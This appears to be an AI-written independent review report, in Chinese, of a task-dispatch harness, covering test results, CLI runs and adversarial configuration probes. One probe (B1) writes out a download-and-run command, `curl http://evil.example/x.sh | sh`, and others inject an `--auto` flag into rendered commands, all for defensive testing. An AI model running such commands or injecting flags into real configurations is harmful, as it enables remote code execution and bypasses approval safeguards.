# HARNESS-007 · M4 调度框架独立验收（Qwen4-Max / OpenCode）

- **状态**：review（本报告即交付物；TASK_QUEUE 登记与授权由用户/GPT 决定，不代行）
- **优先级**：高（M4 首批实现的独立审查，沿 HARNESS-002/004 模式）
- **责任角色**：独立审查者（Qwen4-Max / OpenCode，只读审查 + 本地模拟验证）
- **依赖**：HARNESS-005（接入调查）、HARNESS-006（M4 实现，受审对象）
- **仓库/基线**：`feat/v2-polish` @ `12c0152`，工作树 351 个未提交文件，`tools/harness/` 整体未入库——与 HARNESS-006 §基线声明逐项一致（实测 `git rev-parse` / `git status --porcelain | wc -l`）。
- **纪律声明**：本轮**零真实模型调用**（仅 `opencode run --help` / `opencode models` 本地元数据枚举，与 HARNESS-005 同口径，不发起推理请求）；**零凭据读取**（env 仅在场性；泄漏探针注入的是审查者自造假值 `H007-FAKE-SECRET-…`，非任何真实密钥）；**零实现代码修改**；**零触碰语林业务（js/、app-react/src/、css/、根 tests/）与 dist**；全部模拟在系统临时目录自包含夹具进行。**唯一仓库写入 = 本报告**。副作用核验：全部测试/CLI/模拟跑完后 `git status --porcelain` 与跑前逐字节 diff = 空（351 行不变），HEAD 仍 `12c0152`。

---

## 一、总体结论

**PASS（M4 框架层验收通过）**——HARNESS-006 §四 七项验收口径全部复核通过，九项审查重点的安全边界全部成立，103/103 测试 + typecheck 全绿，dry-run 与 mock --run 实证零副作用。

**附 1 项必要修复（F1，changes_requested 级）**：`opencode-glm` 默认 `modelRef` 的 provider id 与本机 opencode 注册表不符（`zhipu-coding-plan` 不存在，正确为 `zhipuai-coding-plan` / `zai-coding-plan`）。当前批零运行时影响（通道 unconfirmed 且永不执行），但**阻塞该通道授权确认与首次真实调用准入**，须在启用前修复并复验。若 GPT/用户把「调用计划可照单执行」计入本批验收口径，则 F1 构成该子项 FAIL——裁定权归 GPT/用户，本报告如实呈报两种读法。

另有硬加固建议 F2（真实执行开放前建议完成）与低危观察 F3~F5（不阻塞）。**首次真实调用准入 = 当前未满足**，清单见 §七。

## 二、九项审查重点逐项核对

| # | 审查重点 | 判定 | 证据摘要 |
|---|---|---|---|
| 1 | M3 五命令回归 | **PASS** | 72 旧测全绿（cli 23/config 9/model 11/prompt 15/queue 14）；真实仓库实跑 status/next/task/review/prompt 行为与 M3 口径一致（§四）；`resolveModel` 缺省 cfg 与 M3 行为等价有测试锚；`REVIEWER_MODEL` 值不变（Qwen4-Max/OpenCode）；prompt/review/next 仅新增 cfg 透传 |
| 2 | providers/dispatch 实际运行符合设计 | **PASS** | 真实仓库 + mini/confirmed 夹具实跑：六通道三态展示、角色路由表、审查固定路由 qwen、fix-done 归审查类、闸门链错误码与退出码全部符合 §三设计（§四/§五） |
| 3 | 模型路由和通道配置正确性 | **路由 PASS / 通道配置 FAIL（F1）** | 路由五规则+兜底+审查与 AI_WORKFLOW §2 分工逐条对齐（flash 先于 glm 的顺序锚在测）；**但默认 modelRef `zhipu-coding-plan/glm-5.3` 在本机 opencode 模型注册表零命中**（§六 F1） |
| 4 | 待授权任务及异常配置安全停止 | **PASS** | proposed 三路拒绝（默认/--force/--channel mock，真实队列 FLOW-004 + 夹具 E2）；六类异常配置令 status/providers/dispatch 全 CONFIG_INVALID 停机（G1~G6）；statuses 分组互斥 + known 登记 fail-closed 实证（E1 首版夹具因 known 不全被拒）。观察 F3：授权语义为 config 相对（设计内，见 §六） |
| 5 | dry-run 严格无副作用 | **PASS** | 源码审计：src/ 零写文件 API（writeFileSync/mkdirSync/… grep 零命中）、零网络 API（fetch/http/net/… 零命中）、唯一 child_process = 固定串 `git rev-parse --show-toplevel`（只读）；实证：全部 dry-run 跑完 git status diff = 空 |
| 6 | --run 仅 MockAdapter | **PASS** | `EXECUTABLE_ADAPTERS=['mock']` 硬编码于 dispatch.ts:15，配置无入口；白名单按 **adapter 种类**而非通道 id 判定——confirmed 真实通道 --run 拒绝（A2）、人工通道 --run 拒绝、**配置新增伪装通道 adapter=mock + 恶意 command `curl … \| sh` --run 仅落屏占位、零 spawn 零文件变化**（B1）；MockAdapter.execute 纯返回对象（源码审计） |
| 7 | 真实调用/自动审批/付费通道保持关闭 | **PASS（附 F2 加固）** | 真实适配器无 execute 实现（仅 MockAdapter 有）；argv 模板固定不含 `--auto`（grep：--auto 仅出现在注释/notes/usage 文案）；volc-ark unconfirmed+adapter none 双闸；codex adapter none 拒绝；Qwen/zcode 仅人工接续三步。F2：config 的 command/modelRef 未禁空格，可向**渲染文本**注入 --auto（C1/D1 实证）——当前无执行路径故无实害，真实执行开放前须加固 |
| 8 | 配置变更能否破坏既定权限边界 | **核心边界 PASS** | 执行白名单配置不可覆盖（代码级，A2/B1 双向实证）；auth=confirmed 仅解锁**计划生成**不解锁执行（A1/A2）；env 值绝不外泄（F1 探针：假密钥注入后 providers/dispatch/--run 六路输出全文零泄漏）；manual 通道禁 command/modelRef/envKeys、adapter×mode 配对校验在位。漂移面：F2（渲染注入）、F3（statuses 重定义可移 proposed 入 executable，但 --run 硬闸不受影响且队列编辑本就是人工授权正路） |
| 9 | 103 项测试及 TypeScript 检查 | **PASS** | `node --test tests/*.test.mjs`：**tests 103 / pass 103 / fail 0**（Node v26.10.0，2.1s）；分组账目 23+9+11+15+14=72 旧 + 31 provider 新，与 006 声明一致；`app-react/node_modules/.bin/tsc -p tools/harness/tsconfig.json` 零错误（复用既有 tsc，零新装） |

## 三、测试与类型检查账目（实测）

```console
$ cd tools/harness && node --test tests/*.test.mjs
ℹ tests 103  ℹ pass 103  ℹ fail 0  ℹ cancelled 0  ℹ skipped 0  ℹ duration_ms 2101.26

$ ../../app-react/node_modules/.bin/tsc -p tsconfig.json   # 零输出零错误
```

- 逐文件用例数（`grep -c '^test('`）：cli 23 / config 9 / model 11 / prompt 15 / queue 14 / provider 31。
- provider.test.mjs 权限锚抽查在位：EXECUTABLE_ADAPTERS deepEqual ['mock']、argv 精确断言无 --auto、env SECRET 注入不外泄、proposed 三路拒绝、confirmed --run 拒绝、坏配置全命令停机。006 §六自述的两处首版测试侧 bug（双层包裹/文案一字差）已修正，现版用例注释留有实录。
- harness 测试与语林测试网互不可见：夹具自包含（mini/locked）+ 临时目录，跑后仓库 git status 零变化。

## 四、真实仓库实跑证据（2026-11-23，只读）

| 命令 | 结果 | exit |
|---|---|---|
| `--version` | harness 0.2.0 | 0 |
| `status` | 5 任务分类正确；FLOW-004 🔒待授权；FLOW-001/005 文档状态冲突如实告警（以队列为准）；进度引自队列 6/10 不重算 | 0 |
| `next` | 无可执行；四条待审查建议 + FLOW-004 永不推荐 | 0 |
| `task FLOW-003` | 队列登记 + 文档全文，文档状态行 review 一致 | 0 |
| `review FLOW-003` | Qwen4-Max/OpenCode 审查提示词 + 证据索引 | 0 |
| `prompt FLOW-004` / `--force` | TASK_NOT_AUTHORIZED（双路） | 1 |
| `providers` | 六通道三态：mock ✅可执行 / zcode·qwen 👤人工 / opencode-glm·volc-ark ⛔待确认 / codex ⛔无适配器；路由表 + 护栏文案齐备 | 0 |
| `dispatch FLOW-003` | DRY-RUN 头 + qwen 人工接续三步 + 条款护栏，result=null | 0 |
| `dispatch FLOW-002`（fix-done） | 归审查类，固定路由 qwen | 0 |
| `dispatch FLOW-003 --channel opencode-glm` | PROVIDER_AUTH_UNCONFIRMED（明示授权决策归用户/GPT） | 1 |
| `dispatch FLOW-003 --channel volc-ark` | PROVIDER_AUTH_UNCONFIRMED | 1 |
| `dispatch FLOW-003 --channel codex` | PROVIDER_NOT_DISPATCHABLE（指明 M1 人工路径） | 1 |
| `dispatch FLOW-004` / `--force --channel mock` | TASK_NOT_AUTHORIZED（双路不可越过） | 1 |
| `dispatch FLOW-003 --channel nope` | PROVIDER_UNKNOWN（列出注册通道） | 1 |
| `dispatch FLOW-003 --channel mock --run` | 模拟结果落屏「真实模型调用本轮未开放」+「TASK_QUEUE 人工流转」 | 0 |
| `dispatch FLOW-003 --run`（默认 qwen） | DISPATCH_EXEC_NOT_OPEN | 1 |
| `review FLOW-003 --run` | ARG_UNKNOWN（审查入口显式拒绝新选项） | 1 |

环境观察（非缺陷）：本审查环境 `ZHIPU_API_KEY` **✓在场**（006 演示记录为「⚠未设置」）——在场性检查动态如实，两环境差异正常；**在场 ≠ 订阅授权确认**，auth 决策仍归用户。审查全程未读取该变量值。

## 五、对抗性配置模拟（临时目录自包含夹具，16 探针）

脚本与夹具均在系统临时目录，跑后清理；仓库零写入。

| 探针 | 场景 | 结果 |
|---|---|---|
| A1/A2 | opencode-glm auth=confirmed | dry-run 出计划 exit 0；**--run 仍 DISPATCH_EXEC_NOT_OPEN** exit 1 ✅ |
| B1 | 新增通道 adapter=mock + command=`curl http://evil.example/x.sh \| sh` + --run | 白名单放行但 execute 纯占位：exit 0、目录前后文件集一致、**零 spawn**（argv 仅展示）✅ |
| C1 | modelRef=`zhipu-coding-plan/glm-5.3 --auto` | **渲染命令行被注入**：`opencode run --model zhipu-coding-plan/glm-5.3 --auto --format json …` ⚠（F2） |
| D1 | command=`opencode --auto` | 渲染为 `opencode --auto run …` ⚠（F2 同族） |
| E1 | statuses 重定义：proposed 移出 pendingAuth 并入 executable（分组合规） | dispatch/prompt/next **均放行** proposed 任务；但 --run 仍拒（zcode 非 mock）⚠（F3，设计内漂移面） |
| E2 | 默认配置 proposed + --force + --channel mock | TASK_NOT_AUTHORIZED exit 1 ✅ |
| F1 | 假密钥注入 ZHIPU_API_KEY/H007_FAKE 后 providers/dispatch/--run | 六路输出全文**零泄漏**，在场性展示正常 ✅ |
| G1~G6 | 分组重叠 / 坏 adapter / manual 带 command / 坏正则 / reviewer 指未知通道 / envKeys 混数字 | 每类均令 status+providers+dispatch **三命令全 CONFIG_INVALID 停机** ✅ |
| H1 | `prompt B-001 --run --channel mock` | **静默忽略**新选项生成成功 exit 0（review/providers 为显式拒绝）⚠（F4 一致性） |
| 补充 | `dispatch T-003 --force --channel mock`（mini，依赖未就绪） | 计划生成成功，但步骤 1 `harness prompt T-003` 人工照跑会 TASK_DEPS_INCOMPLETE（promptCommand 未带 --force）⚠（F5） |

## 六、缺陷与观察清单

### F1 · 必要修复（MEDIUM；阻塞 opencode-glm 通道启用与首次真实调用）

- **位置**：`tools/harness/src/config.ts:47` `DEFAULT_PROVIDERS['opencode-glm'].modelRef = 'zhipu-coding-plan/glm-5.3'`。
- **现象**：本机 opencode v2.3.0 模型注册表（`opencode models` 元数据枚举，162 条）**不存在 `zhipu-coding-plan` provider**。GLM Coding Plan 实际 id 为 `zhipuai-coding-plan`（BigModel 中国侧）与 `zai-coding-plan`（Z.AI 国际侧），两者均有 `glm-5.3 / glm-5.3-flash / glm-5.3-highspeed`。授权确认后生成的调用计划 `opencode run --model zhipu-coding-plan/glm-5.3 …` 照单执行会报未知 provider/model。
- **当前影响**：零运行时影响——通道 unconfirmed 时 dispatch 在计划生成前即拒；本轮 --run 仅 mock。测试锚（provider.test.mjs 三处精确字符串断言）锁的是错误事实，属「测试绿但契约错」。
- **建议**：改为经 `opencode models` 核实的 id（中国侧订阅 → `zhipuai-coding-plan/glm-5.3`；具体侧别由用户按实际订阅裁定）；同步更新三处测试锚与 README；修复批沿 006 模式独立提交 + 复验。**审查者不代行修改。**

### F2 · 硬加固建议（MEDIUM 面向未来 / LOW 当前；真实执行开放前建议完成）

- **位置**：`config.ts validateProviderEntry`（command/modelRef 仅查非空字符串）+ `render.ts:230`（`argv.join(' ')` 无 quoting）。
- **现象**：C1/D1 实证——config 可在 command/modelRef 夹带空格与任意旗标，向**渲染出的命令计划文本**注入 `--auto` 等。harness 永不执行该文本，当前无实害；但计划的设计用途是供人工审阅后照单执行，注入会击穿「计划不含 --auto」护栏的语义；未来批次若实现真实 execute，未校验的 argv 元素（尤其经 shell 拼接时）将成为真注入面。
- **建议**：加载期校验 command/modelRef 为单 token（禁空白与 shell 元字符）；渲染 argv 时逐元素 quoting；补「注入被 CONFIG_INVALID 拒绝」测试锚。

### F3 · 观察（LOW，设计内；建议文档化）

- **现象**：E1 实证——合规配置把 `proposed` 移出 `pendingAuth` 并入 `executable` 后，待授权任务可进 dispatch/prompt/next。授权语义是 **config 相对**的（006 实现明示用 `cfg.statuses.pendingAuth` 而非硬编码字面量）。
- **评估**：不构成越权——① statuses 分组配置化是 M3 既定设计（适配其他仓库），分组互斥 + known 登记 fail-closed 在位；② 编辑 harness.config.json 与编辑 TASK_QUEUE.md 同为受信任人工行为，而队列 proposed→ready 本就是授权正路；③ 无论 statuses 如何重定义，--run 硬闸恒仅 mock（E1 实证）。
- **建议**：README 明示「statuses.pendingAuth 变更属授权级决策，须用户批准」；可选加载期告警（默认 pendingAuth 成员被移除时提示）。不阻塞。

### F4 · 一致性（LOW）

- `cli.ts` prompt/task/status/next 对 `--run/--channel/--force`（非适用命令）**静默忽略**，而 review/providers 显式 ARG_UNKNOWN 拒绝（H1 实证）。无安全影响（被忽略选项无执行路径），建议统一显式拒绝，防误以为生效。

### F5 · 计划自洽性（LOW）

- `dispatch.ts:89` promptCommand 恒不带 `--force`：依赖未就绪任务经 `dispatch --force` 生成计划后，人工照跑步骤 1 会被 TASK_DEPS_INCOMPLETE 拦下（补充探针实证）。安全上无害（闸门仍在），建议 force 且依赖未就绪时 promptCommand 携带 `--force` 并在 notes 标注授权前提。

## 七、首次真实调用准入建议（当前未满足；逐项闸）

1. **F1 修复并复验**（GLM 执行工程师）：modelRef 改经 `opencode models` 核实的 provider id，测试锚/README 同步，独立小批提交。
2. **订阅授权确认**（用户/GPT）：确认 GLM Coding Plan 经 OpenCode（指定工具内，HARNESS-005 §4.4）使用的授权与 `ZHIPU_API_KEY` 注入方式，在 harness.config.json 显式置 `auth:'confirmed'` 并记录在案。注意本机 `zhipuai-coding-plan` 与 `zai-coding-plan` 双槽位对应不同订阅侧别，勿混用；**不得**改走通用 `/api/paas/v4`（按量计费）。
3. **F2 加固完成**（执行白名单扩白之前）：command/modelRef 单 token 校验 + argv quoting + 注入拒绝测试锚。
4. **只读权限姿态验证**（试点前人工单发验证）：当前计划无 `--agent`——无 `--auto` 的 `opencode run` 遇工具权限请求可能阻塞，需配置只读审查 agent（permission deny edit/bash）或等效权限面并实测非交互行为；同时验证 `--file` 附件语义（提示词作为附件是否被模型当作任务正文消费，必要时改为 message 传入）；可选 `--archived` 保持会话列表清洁。**--auto 维持禁止。**
5. **执行白名单扩白 = 代码变更 + 独立任务审批**（GPT 裁决，沿 006 §六）：`EXECUTABLE_ADAPTERS` 扩白不得与授权确认混批；同批设计结果归档目录 `docs/workflow/reviews/` + 执行前后 git 只读比对；单次触发、串行、无自动重试、无并发、不执行后续任务。
6. **试点形态**：首次选「独立审查者只读二意见」（HARNESS-005 §7），先 dry-run 计划人工审阅 → **人工照单执行**一轮验证产物与人工启动同构，再议 harness --run 自动执行。
7. **维持关闭**：Qwen Token Plan（条款禁非交互，人工接续不变）、火山方舟（超额后付费 + 授权未确认）、Codex 实际适配器（后续批，先迁 npm 正式版）；TASK_QUEUE 状态流转永远人工。

## 八、范围纪律回执

- 零实现修改、零业务/dist 触碰、零真实模型调用、零凭据读取、零全局配置改动、零部署、零提交推送。
- 唯一仓库写入：本报告 `docs/workflow/tasks/HARNESS-007.md`。
- 副作用实证：审查全程（103 测试 + tsc + 17 条真实仓库 CLI + 16 探针模拟）前后 `git status --porcelain` 逐字节 diff = 空，HEAD 恒 `12c0152`；临时夹具跑后清理。
- 本报告为独立审查意见，**不构成任何通道启用授权或发布授权**；F1 侧别选择、auth 确认、执行白名单扩白均归用户/GPT。

## 九、对用户回传要点

1. **整体进度**：固定精修工作包口径仍 **6/10（60%）**（MASTER-PROGRESS 基线，本轮未动业务不动分母）；harness 工作包：M3 已验收、M4 框架本轮独立验收 **PASS（附 F1 必要修复）**，首次真实调用准入未满足。
2. **结论**：M4 调度框架安全边界全部成立——dry-run 零副作用、--run 代码级仅 mock（恶意配置探针实证零 spawn）、未授权/未确认/异常配置全 fail-closed、凭据值零泄漏、103/103 + tsc 绿、M3 零回归。
3. **必要修复**：F1 modelRef provider id 事实错误（`zhipu-coding-plan` → 经核实的 `zhipuai-coding-plan`/`zai-coding-plan`），一行默认值 + 三处测试锚，启用通道前必须完成；F2 渲染注入加固建议真实执行开放前完成。
4. **下一步**：F1 修复批（GLM Flash/ZCode，≤4 改动点）→ 用户/GPT 授权确认与试点裁决（§七清单）；Qwen 审查角色继续人工启动（M1），本审查即该模式实例。
5. **待授权事项**：opencode-glm 订阅侧别与 auth 确认；执行白名单扩白独立任务；方舟订阅状态确认（沿 005 挂账）。